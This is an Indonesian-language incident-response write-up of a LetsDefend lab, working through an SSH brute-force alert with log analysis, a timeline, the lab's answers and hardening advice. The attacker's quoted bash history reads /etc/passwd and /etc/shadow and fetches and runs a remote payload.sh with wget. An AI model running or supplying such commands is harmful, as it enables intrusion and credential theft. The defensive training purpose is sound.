# 🚩 Brute Force Investigation — Write-up

| Field | Detail |
|-------|--------|
| **Platform** | LetsDefend |
| **Category** | Log Analysis / Incident Response |
| **Difficulty** | Medium |
| **Date** | 2025-01-15 |
| **Tools Used** | SIEM (Wazuh), Linux CLI, AbuseIPDB, Splunk |
| **MITRE ATT&CK** | T1110.001 — Brute Force: Password Guessing |

---

## 📋 Deskripsi Kasus

> Sebuah alert masuk pukul 02:37 WIB: sistem SIEM mendeteksi ratusan failed login attempt ke server SSH Ubuntu dalam waktu kurang dari 10 menit. Tim SOC diminta menginvestigasi apakah serangan ini berhasil menembus sistem, mengidentifikasi sumber serangan, dan menentukan apakah ada akun yang berhasil diakses.

---

## 🔍 Proses Investigasi

### Step 1: Triage Alert

Pertama, saya cek alert yang masuk di SIEM dan memverifikasi apakah ini True Positive.

**Alert yang diterima:**
```
[ALERT] Multiple Failed SSH Login Attempts
Severity  : HIGH
Source IP : 185.220.101.47
Target    : 10.0.0.15 (prod-server-01)
Count     : 847 attempts in 8 minutes
Time      : 2025-01-15 02:37:14 UTC
```

**Triage Decision:** ✅ True Positive — 847 attempt dalam 8 menit jelas bukan perilaku normal.

---

### Step 2: Analisis Auth Log

```bash
# Filter log untuk IP penyerang
grep "185.220.101.47" /var/log/auth.log | head -20
```

Output yang didapat:
```
Jan 15 02:37:14 prod-server-01 sshd[1423]: Failed password for invalid user admin from 185.220.101.47 port 54821 ssh2
Jan 15 02:37:15 prod-server-01 sshd[1424]: Failed password for invalid user root from 185.220.101.47 port 54822 ssh2
Jan 15 02:37:15 prod-server-01 sshd[1425]: Failed password for invalid user administrator from 185.220.101.47 port 54823 ssh2
Jan 15 02:37:16 prod-server-01 sshd[1426]: Failed password for deploy from 185.220.101.47 port 54824 ssh2
Jan 15 02:37:16 prod-server-01 sshd[1427]: Failed password for ubuntu from 185.220.101.47 port 54825 ssh2
...
Jan 15 02:45:03 prod-server-01 sshd[2891]: Accepted password for deploy from 185.220.101.47 port 55103 ssh2
```

🚨 **Temuan Kritis:** Pada pukul 02:45:03, terdapat **Accepted password** untuk user `deploy`! Akun berhasil dibobol.

---

### Step 3: Hitung Statistik Serangan

```bash
# Hitung total attempt
grep "185.220.101.47" /var/log/auth.log | grep "Failed" | wc -l
# Output: 847

# Lihat username yang dicoba
grep "185.220.101.47" /var/log/auth.log | grep "Failed" \
  | awk '{print $9}' | sort | uniq -c | sort -rn | head -10
```

```
 312 root
 198 admin
  87 ubuntu
  63 deploy
  52 administrator
  44 user
  38 test
  31 pi
  22 postgres
```

**Pola serangan:** Mencoba username umum (dictionary attack), bukan brute force karakter per karakter.

---

### Step 4: Investigasi Aktivitas Setelah Login

```bash
# Cek aktivitas user 'deploy' setelah login
grep "deploy" /var/log/auth.log | grep "2025-01-15 02:4"

# Cek command yang dijalankan (jika bash history tersedia)
cat /home/deploy/.bash_history
```

```bash
# Bash history mencurigakan:
whoami
id
uname -a
cat /etc/passwd
cat /etc/shadow
wget http://185.220.101.47/payload.sh
chmod +x payload.sh
./payload.sh
```

🚨 **Temuan Kritis:** Attacker melakukan **privilege enumeration** dan mencoba **download payload** dari IP yang sama!

---

### Step 5: Analisis IOC

**IP Reputation Check (AbuseIPDB):**
```
IP Address    : 185.220.101.47
ISP           : Tor Exit Node / Abuse-reported
Country       : Germany (DE)
Confidence    : 98% malicious
Reports       : 2,847 reports (SSH brute force)
Last Reported : 2025-01-15
```

**Temuan:** IP ini adalah **Tor exit node** yang sudah di-report ribuan kali untuk aktivitas brute force SSH.

---

### Step 6: Timeline Rekonstruksi

| Waktu (UTC) | Event |
|-------------|-------|
| 02:37:14 | Brute force dimulai dari 185.220.101.47 |
| 02:37:14 – 02:45:02 | 847 failed login attempt (8 menit 48 detik) |
| 02:45:03 | **Login BERHASIL sebagai user `deploy`** |
| 02:45:09 | Attacker menjalankan `whoami`, `id`, `uname -a` |
| 02:45:22 | Attacker membaca `/etc/passwd` dan `/etc/shadow` |
| 02:45:47 | Attacker download `payload.sh` dari C2 server |
| 02:46:01 | Payload dieksekusi |
| 02:51:00 | Alert terdeteksi oleh SIEM (14 menit setelah mulai) |

---

## ✅ Jawaban / Flags

| Pertanyaan | Jawaban |
|-----------|---------|
| IP penyerang | `185.220.101.47` |
| Waktu serangan dimulai | `2025-01-15 02:37:14 UTC` |
| Total attempt gagal | `847` |
| Akun yang berhasil dibobol | `deploy` |
| Teknik MITRE | `T1110.001` |
| URL payload | `http://185.220.101.47/payload.sh` |
| Apakah ada lateral movement? | Tidak ditemukan dalam window investigasi |

---

## 🎯 Lessons Learned

1. **Password lemah adalah akar masalah** — akun `deploy` menggunakan password yang ada di wordlist umum.
2. **SSH tidak boleh exposed ke internet** — gunakan VPN atau bastion host sebagai perantara.
3. **Fail2Ban wajib aktif** — dengan konfigurasi yang tepat, serangan ini bisa dihentikan di attempt ke-5.
4. **Monitoring pukul 02.00-05.00** penting — banyak serangan memanfaatkan jam sepi.
5. **Alert lag 14 menit** menunjukkan threshold SIEM perlu diturunkan untuk SSH brute force.

---

## 🛡️ Rekomendasi

1. Nonaktifkan password authentication SSH, gunakan key-based auth
2. Implementasi Fail2Ban dengan threshold 3 attempt/10 menit
3. Pindahkan SSH ke port non-standard (bukan 22)
4. Aktifkan MFA untuk semua remote access
5. Reset akun `deploy`, audit semua file yang dimodifikasi

---

## 🔗 Referensi

- [MITRE ATT&CK T1110.001](https://attack.mitre.org/techniques/T1110/001/)
- [AbuseIPDB](https://www.abuseipdb.com)
- [Fail2Ban Documentation](https://www.fail2ban.org/wiki/index.php/Main_Page)
